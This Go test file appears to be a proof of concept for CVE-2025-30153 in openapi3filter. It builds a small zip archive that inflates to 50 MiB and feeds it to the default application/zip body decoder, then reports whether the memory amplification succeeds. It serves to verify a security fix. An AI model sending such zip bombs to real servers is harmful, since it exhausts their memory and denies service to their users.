package openapi3filter

import (
	"archive/zip"
	"bytes"
	"fmt"
	"testing"
)

// PoC for CVE-2025-30153 (data amplification / zip-bomb in openapi3filter).
// The package auto-registers a body decoder for "application/zip"
// (zipFileBodyDecoder) in init(), and that decoder reads the entire archive and
// decompresses every entry fully into an in-memory string with no size limit.
// A tiny crafted ZIP therefore expands to hundreds of MB of server memory when
// a multipart/form-data (or application/zip) request body is validated. The fix
// stops registering the zip decoder by default, so RegisteredBodyDecoder
// returns nil for "application/zip".
func TestPocOracleZipBombDefaultDecoder(t *testing.T) {
	dec := RegisteredBodyDecoder("application/zip")
	if dec == nil {
		fmt.Println("no body decoder registered for application/zip by default -> zip bomb not reachable")
		fmt.Println("POC_BLOCKED")
		return
	}

	// Build a zip bomb: a tiny compressed archive that inflates to 50 MiB.
	const uncompressed = 50 * 1024 * 1024
	var zbuf bytes.Buffer
	zw := zip.NewWriter(&zbuf)
	w, err := zw.Create("bomb.bin")
	if err != nil {
		t.Fatalf("zip create: %v", err)
	}
	chunk := make([]byte, 1<<20) // 1 MiB of zeros, highly compressible
	for i := 0; i < uncompressed/len(chunk); i++ {
		if _, err := w.Write(chunk); err != nil {
			t.Fatalf("zip write: %v", err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("zip close: %v", err)
	}
	compressed := zbuf.Len()

	// Feed the bomb through the AUTO-REGISTERED application/zip decoder.
	out, err := dec(bytes.NewReader(zbuf.Bytes()), nil, nil, nil)
	if err != nil {
		t.Fatalf("decode: %v", err)
	}
	s, _ := out.(string)
	ratio := float64(len(s)) / float64(compressed)
	fmt.Printf("application/zip auto-registered; %d compressed bytes inflated to %d bytes in memory (%.0fx amplification)\n",
		compressed, len(s), ratio)

	if len(s) >= uncompressed && ratio > 50 {
		fmt.Println("POC_EXPLOIT_SUCCEEDED")
	} else {
		fmt.Println("POC_BLOCKED")
	}
}
